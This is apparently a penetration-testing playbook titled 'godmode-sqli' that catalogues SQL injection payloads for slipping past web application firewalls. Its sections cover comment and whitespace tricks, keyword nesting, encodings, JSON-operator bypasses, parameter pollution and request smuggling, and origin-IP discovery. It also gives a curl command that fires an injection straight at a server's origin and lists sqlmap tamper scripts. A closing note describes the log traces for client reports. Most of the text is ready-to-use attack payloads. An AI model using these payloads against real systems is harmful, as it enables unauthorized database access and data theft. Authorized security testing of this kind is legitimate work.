# SQLi WAF / Filter Bypass Playbook — `godmode-sqli`

Each technique is paired with the defense it defeats and what it leaves in logs. Authorized testing only. **Fingerprint the WAF first** (`wafw00f`), then craft — don't spray a generic list.

---

## 1. Whitespace removal / keyword spacing

| Defeats | Technique |
|---|---|
| regex expecting ` ` between keywords | `UNION/**/SELECT`, `UNION(SELECT(1))`, `UNION%0aSELECT`, `UNION%A0SELECT` |
| | `/**/`, `/*!*/`, `+`, `%09 %0a %0b %0c %0d %a0`, parentheses `(1)=(1)` |

```sql
'/**/OR/**/1=1-- -
'%0bOR%0b1=1-- -
'UNION(SELECT(username)FROM(users))-- -
```

## 2. Inline / versioned comments (MySQL)

```sql
'/*!50000UNION*//*!50000SELECT*/1,2-- -     -- versioned comment executes in MySQL
'UN/**/ION SE/**/LECT 1-- -
```

## 3. Keyword-strip resilience (one-pass filters)

```sql
'UNIOUNIONN SELSELECTECT 1-- -      -- if the WAF removes one "UNION"/"SELECT", the inner survives
'ununionion selselectect 1-- -
```

## 4. Case & encoding

```sql
'UnIoN sElEcT 1-- -                 -- case toggle
%27%20OR%201=1                      -- URL-encode
%2527 ...                           -- double URL-encode (proxy decodes twice)
0x61646d696e                        -- hex literal instead of 'admin'
CHAR(97,100,109,105,110)            -- char-build string (MySQL/MSSQL)
CHR(97)||CHR(100)                   -- Oracle/Postgres
'; EXEC('SEL'+'ECT 1')              -- MSSQL dynamic concat
```

## 5. Logical / operator equivalents

```sql
' OR 1=1            -> ' OR 2>1 / ' OR 'a'='a' / ' OR 1 LIKE 1 / ' OR 1 BETWEEN 0 AND 2
' AND               -> ' && / %26%26
whitespace          -> ' OR(1)=(1)
= blocked           -> ' OR 1 LIKE 1 / ' OR 1 REGEXP 1 / ' OR 1 IN (1)
```

## 6. Comment / terminator variants

```sql
-- -        #        %23        /*        ;%00        `null byte`
' OR 1=1-- -      ' OR 1=1#      ' OR 1=1/*      ' OR '1'='1
```

## 7. JSON-based bypass (Claroty Team82, 2022 — still effective)

Many signature WAFs don't parse DB JSON operators; the DB does:

```sql
-- PostgreSQL/MySQL JSON operators the WAF may not normalize
' OR '1'='1'||'{"a":"b"}'::jsonb ? 'a'-- -
-- wrap the payload so the SQL keyword sits inside JSON syntax
'{"$where":"1==1"}'
-- PostgreSQL ->, ->>, @>, #> operators in the injected expression
```

## 8. HTTP-layer tricks (get the payload past the WAF, not the parser)

- **Parameter pollution:** `?id=1&id=' OR 1=1-- -` — backend takes the last/first; WAF may inspect the other. (See `godmode-parameter-pollution`.)
- **Chunked transfer-encoding / content-type confusion** so the WAF doesn't reassemble the body.
- **Oversized body / junk padding** before the payload to exceed WAF inspection limits.
- **HTTP/2 → HTTP/1 desync** to smuggle the payload past the front-end WAF (see `godmode-request-smuggling`).
- **Alternate content-types:** send the param as JSON when the WAF only models form bodies, or vice-versa.

## 9. Origin-IP discovery (bypass the WAF entirely)

If the WAF is a cloud front (Cloudflare/Akamai/etc.), find the origin and hit it directly:
```bash
# historical DNS, cert transparency, SSRF leaks, favicon hash, misconfigured Host
# crt.sh, securitytrails, shodan 'ssl.cert.subject.CN', untrusted vhost on origin IP
curl -H 'Host: target.com' https://<origin-ip>/vuln?id=' OR 1=1-- -
```

## 10. sqlmap tamper scripts (automation)

```bash
sqlmap -r req.txt --tamper=space2comment,between,randomcase,charencode
# common sets by WAF behaviour:
#  spacing WAF:     space2comment,space2dash,space2mysqlblank
#  keyword WAF:     randomcase,versionedkeywords,versionedmorekeywords (MySQL)
#  = / quotes:      between,equaltolike,apostrophemask,charencode,charunicodeencode
#  generic:         modsecurityversioned,modsecurityzeroversioned
sqlmap -r req.txt --list-tampers    # see all
```

## Detection note (for the report)
Each bypass leaves tells: comment/encoding density, repeated near-identical requests (blind), `information_schema` access from the app account, origin-direct traffic skipping the WAF, and timing spikes. Tie the chosen bypass to what the client's WAF/monitoring did or didn't catch — the bypass working silently *is* the finding.
